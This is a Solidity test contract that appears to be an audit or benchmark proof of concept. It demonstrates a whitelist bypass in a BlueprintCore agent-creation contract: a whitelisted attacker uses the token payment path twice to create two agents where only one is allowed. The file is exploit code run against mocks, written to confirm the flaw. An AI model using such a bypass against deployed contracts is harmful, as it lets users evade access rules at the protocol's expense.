// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_96_L10_r1 is ExhibitHarness {
    address attacker = makeAddr("attacker");
    address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be8ff578);

    function _setup() private {
        // admin configures payment token and cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1e18);
        // owner whitelists the attacker
        blueprint.addWhitelistAddress(attacker);
        // fund attacker (mock token, deployer mints)
        mockToken.mint(attacker, 10e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        _attacker(attacker);
        _protocol(address(blueprint));

        string memory proposal = "cHJvcG9zYWw=";
        string memory url = "https://app.crestal.network";

        // attacker approves protocol to charge the create-agent fee (normal use)
        vm.startPrank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.stopPrank();

        // attacker creates a FIRST agent via the token path
        vm.prank(attacker);
        bytes32 rid1 = blueprint.createAgentWithToken(
            bytes32("project-attacker-1"), proposal, workerAddress, url, address(mockToken)
        );
        assertTrue(rid1 != 0, "first creation failed");
        // whitelist status was NOT updated to Pickup
        assertTrue(
            blueprint.whitelistUsers(attacker) == BlueprintCore.Status.Issued,
            "whitelist status unexpectedly consumed"
        );

        // A second agent creation by the same whitelist user should be forbidden
        // (one agent per whitelist user), but the token path has no such check.
        bytes memory data = abi.encodeCall(
            BlueprintCore.createAgentWithToken,
            (bytes32("project-attacker-2"), proposal, workerAddress, url, address(mockToken))
        );
        bool ok = _bypass("whitelistedUserCreatesSecondAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed: second agent creation reverted");

        // whitelist restriction never enforced: status still Issued, two deployments exist
        assertTrue(
            blueprint.whitelistUsers(attacker) == BlueprintCore.Status.Issued,
            "whitelist one-agent restriction was enforced"
        );
        assertEq(
            blueprint.getLatestDeploymentRequestID(attacker),
            keccak256(
                abi.encodePacked(
                    block.timestamp, attacker, proposal, block.chainid, bytes32("project-attacker-2"), uint256(0)
                )
            ),
            "second deployment not registered"
        );
    }
}
